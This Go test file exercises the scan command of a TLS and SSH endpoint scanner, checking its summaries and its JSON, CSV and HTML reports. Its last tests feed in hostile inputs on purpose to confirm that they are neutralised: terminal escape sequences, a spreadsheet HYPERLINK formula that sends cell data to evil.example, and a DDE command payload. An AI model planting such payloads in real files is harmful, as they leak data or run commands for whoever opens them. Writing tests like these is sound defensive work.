package main

import (
	"bytes"
	"context"
	"encoding/csv"
	"encoding/json"
	"io"
	"net/http"
	"net/http/httptest"
	"net/netip"
	"os"
	"path/filepath"
	"slices"
	"strings"
	"testing"
	"time"

	"github.com/sjoerd305/tlswatch/internal/check"
	"github.com/sjoerd305/tlswatch/internal/probe"
)

// A scan finds the endpoint, checks it as tlswatch check does, prints a
// summary, writes the three reports and exits by the worst severity.
func TestScanCommand(t *testing.T) {
	srv := httptest.NewTLSServer(http.HandlerFunc(func(http.ResponseWriter, *http.Request) {}))
	defer srv.Close()
	_, port, _ := strings.Cut(strings.TrimPrefix(srv.URL, "https://"), ":")
	base := filepath.Join(t.TempDir(), "report")
	var out, errOut bytes.Buffer
	code := scanCmd([]string{"127.0.0.1", "-ports", port, "-rate", "200", "-o", base}, &out, &errOut)
	// The test server's certificate is from no public CA.
	if code != 2 {
		t.Fatalf("exit %d\n%s\n%s", code, out.String(), errOut.String())
	}
	if !strings.Contains(out.String(), "127.0.0.1:"+port) || !strings.Contains(out.String(), "1 TLS endpoint: 1 critical") {
		t.Fatalf("summary:\n%s", out.String())
	}

	var rep scanReport
	b, err := os.ReadFile(base + ".json")
	if err != nil || json.Unmarshal(b, &rep) != nil {
		t.Fatalf("json: %v", err)
	}
	if len(rep.Endpoints) != 1 || rep.Status != "critical" || rep.Ranges[0] != "127.0.0.1/32" || rep.Probed != 1 {
		t.Fatalf("report: %+v", rep)
	}
	e := rep.Endpoints[0]
	if e.SHA256 == "" || len(e.Findings) == 0 || e.Grade == "" {
		t.Fatalf("endpoint: %+v", e)
	}

	f, _ := os.Open(base + ".csv")
	rows, err := csv.NewReader(f).ReadAll()
	f.Close()
	if err != nil || len(rows) != 2 || rows[0][0] != "address" || rows[1][0] != "127.0.0.1" || rows[1][4] != "critical" {
		t.Fatalf("csv: %v %q", err, rows)
	}

	page, err := os.ReadFile(base + ".html")
	if err != nil {
		t.Fatal(err)
	}
	h := string(page)
	for _, want := range []string{"<title>Scan of 127.0.0.1/32 · tlswatch</title>", `class="st sm crit">Critical`, `class="grade `,
		`data:font/woff2;base64,`, `<span class="n">1</span>`, "Findings"} {
		if !strings.Contains(h, want) {
			t.Errorf("html lacks %q", want)
		}
	}
	if strings.Contains(h, `url("../fonts/`) {
		t.Error("html still points at font files instead of carrying them")
	}

	// -insecure: the chain is not judged, and nothing else is wrong.
	out.Reset()
	if code := scanCmd([]string{"127.0.0.1", "-ports", port, "-insecure", "-no-config-test", "-format", "none"}, &out, &errOut); code != 0 {
		t.Fatalf("insecure: exit %d\n%s", code, out.String())
	}
	if strings.Contains(out.String(), "wrote") {
		t.Fatal("-format none wrote a report")
	}
}

// A range with nothing listening is an empty report, exit 0.
func TestScanFindsNothing(t *testing.T) {
	base := filepath.Join(t.TempDir(), "empty")
	var out, errOut bytes.Buffer
	if code := scanCmd([]string{"127.0.0.1", "-ports", "1", "-o", base, "-format", "html"}, &out, &errOut); code != 0 {
		t.Fatalf("exit %d: %s", code, errOut.String())
	}
	page, _ := os.ReadFile(base + ".html")
	if !strings.Contains(out.String(), "No endpoints found") || !strings.Contains(string(page), "No endpoints found") {
		t.Fatalf("summary %q", out.String())
	}
}

func TestScanUsageErrors(t *testing.T) {
	for _, args := range [][]string{{}, {"not-a-range"}, {"10.0.0.0/8"}, {"10.0.0.1", "-ports", "0"}, {"10.0.0.1", "-rate", "999"}, {"10.0.0.1", "-format", "pdf"}} {
		var out, errOut bytes.Buffer
		if code := scanCmd(args, &out, &errOut); code != 2 || out.Len() != 0 || errOut.Len() == 0 {
			t.Errorf("%q: exit %d, stdout %q, stderr %q", args, code, out.String(), errOut.String())
		}
	}
}

// An SSH server the scan finds is checked as check -protocol ssh checks
// one and reported under ssh_endpoints, apart from the TLS endpoints, and
// next to them in the summary, the CSV and the HTML.
func TestScanReportsSSH(t *testing.T) {
	algs := cliModern
	algs.Ciphers = append(slices.Clone(algs.Ciphers), "aes128-cbc")
	stubSSH(t, probe.SSHResult{Host: "10.0.0.9", Port: 2222, Addresses: []probe.SSHAddress{{IP: "10.0.0.9", OK: true, Banner: "SSH-2.0-OpenSSH_8.0",
		Algorithms: algs, StrictKex: true, HostKeys: []probe.SSHHostKey{cliEdA}, KeysChecked: true}}})
	scan := func(context.Context, probe.ScanRequest) (probe.ScanResult, error) {
		return probe.ScanResult{Probed: 1, Hits: []probe.ScanHit{{IP: "10.0.0.9", Port: 2222, Protocol: probe.SSH, Software: "SSH-2.0-OpenSSH_8.0"}}}, nil
	}
	run := scanRun{prefixes: []netip.Prefix{netip.MustParsePrefix("10.0.0.9/32")}, addrs: []netip.Addr{netip.MustParseAddr("10.0.0.9")}, ports: []int{2222},
		rate: 50, timeout: time.Second, configTest: true, warn: 30, crit: 7, workers: 2}
	rep, code, err := runScan(context.Background(), run, io.Discard, scan, nil, nil)
	if err != nil || code != 1 || rep.Status != "warning" {
		t.Fatalf("exit %d %s: %v", code, rep.Status, err)
	}
	if len(rep.Endpoints) != 0 || len(rep.SSHEndpoints) != 1 {
		t.Fatalf("report: %+v", rep)
	}
	e := rep.SSHEndpoints[0]
	if e.Target != "10.0.0.9:2222" || e.Grade != "C" || len(e.Findings) != 1 || e.Findings[0].Kind != string(check.DisallowedAlgorithm) || e.Addresses[0].Software != "SSH-2.0-OpenSSH_8.0" {
		t.Fatalf("ssh endpoint: %+v", e)
	}
	var out bytes.Buffer
	printScanSummary(&out, rep, time.Now())
	if !strings.Contains(out.String(), "10.0.0.9:2222 ssh") || !strings.Contains(out.String(), "SSH-2.0-OpenSSH_8.0") || !strings.Contains(out.String(), "0 TLS endpoints and 1 SSH server: 0 critical, 1 warning") {
		t.Fatalf("summary:\n%s", out.String())
	}
	base := filepath.Join(t.TempDir(), "ssh")
	if _, err := writeScanReport(rep, base, []string{"json", "csv", "html"}); err != nil {
		t.Fatal(err)
	}
	b, _ := os.ReadFile(base + ".json")
	if !strings.Contains(string(b), `"ssh_endpoints": [`) || !strings.Contains(string(b), `"endpoints": []`) || !strings.Contains(string(b), `"disallowed_offered": [`) {
		t.Fatalf("json:\n%s", b)
	}
	f, _ := os.Open(base + ".csv")
	rows, err := csv.NewReader(f).ReadAll()
	f.Close()
	if err != nil || len(rows) != 2 || rows[0][14] != "software" || rows[1][2] != "ssh" || rows[1][5] != "C" || rows[1][14] != "SSH-2.0-OpenSSH_8.0" {
		t.Fatalf("csv: %v %q", err, rows)
	}
	page, _ := os.ReadFile(base + ".html")
	for _, want := range []string{`<span class="tag">ssh</span>`, "SSH-2.0-OpenSSH_8.0", "1 of them SSH", "Disallowed algorithm"} {
		if !strings.Contains(string(page), want) {
			t.Errorf("html lacks %q", want)
		}
	}
}

// A certificate subject or name is chosen by the endpoint; the summary must not
// pass its control characters on to the terminal.
func TestScanSummaryStripsControlCharacters(t *testing.T) {
	rep := scanReport{Endpoints: []checkResult{{
		Target:     "10.0.0.5:443",
		Protocol:   "tls",
		ServerName: "evil\x1b]0;owned\x07.example",
		Status:     "critical",
		Subject:    "CN=\x1b[2K\rok\tx\u009b31m",
		Findings:   []checkFinding{{Kind: "expired"}},
	}}}
	var out bytes.Buffer
	printScanSummary(&out, rep, time.Now())
	s := out.String()
	for _, c := range []string{"\x1b", "\x07", "\r", "\u009b"} {
		if strings.Contains(s, c) {
			t.Fatalf("summary holds %q:\n%q", c, s)
		}
	}
	if !strings.Contains(s, "evil?]0;owned?.example") || !strings.Contains(s, "CN=?[2K?ok?x?31m") || !strings.Contains(s, "expired") {
		t.Fatalf("summary:\n%s", s)
	}
}

// Text a scanned host controls cannot become a spreadsheet formula in the
// CSV: it gets a leading apostrophe, while a negative days_left stays a
// number.
func TestScanCSVDefusesFormulas(t *testing.T) {
	days := -3
	rep := scanReport{
		Endpoints: []checkResult{{Target: "10.0.0.5:443", Protocol: "https", ServerName: "-x.example", Status: "critical", DaysLeft: &days,
			Subject: `=HYPERLINK("http://evil.example/?"&A1,"x")`, Issuer: "+cmd|' /C calc'!A0", SANs: []string{"@SUM(1)", "b.example"},
			Findings: []checkFinding{{Severity: "critical", Kind: "expired", Details: "=1+1"}}}},
		SSHEndpoints: []sshCheckResult{{Target: "10.0.0.9:22", Protocol: "ssh", Status: "ok", Addresses: []sshCheckAddress{{Address: "10.0.0.9", OK: true, Software: "\t=1+1"}}}},
	}
	b, err := scanCSV(rep)
	if err != nil {
		t.Fatal(err)
	}
	rows, err := csv.NewReader(bytes.NewReader(b)).ReadAll()
	if err != nil || len(rows) != 3 {
		t.Fatalf("csv: %v %q", err, rows)
	}
	tls, ssh := rows[1], rows[2]
	want := map[int]string{3: "'-x.example", 6: "-3", 8: `'=HYPERLINK("http://evil.example/?"&A1,"x")`, 9: "'+cmd|' /C calc'!A0", 10: "'@SUM(1) b.example", 13: "critical: expired: =1+1"}
	for i, w := range want {
		if tls[i] != w {
			t.Errorf("column %s: %q, want %q", rows[0][i], tls[i], w)
		}
	}
	if ssh[14] != "'\t=1+1" {
		t.Errorf("software: %q", ssh[14])
	}
}
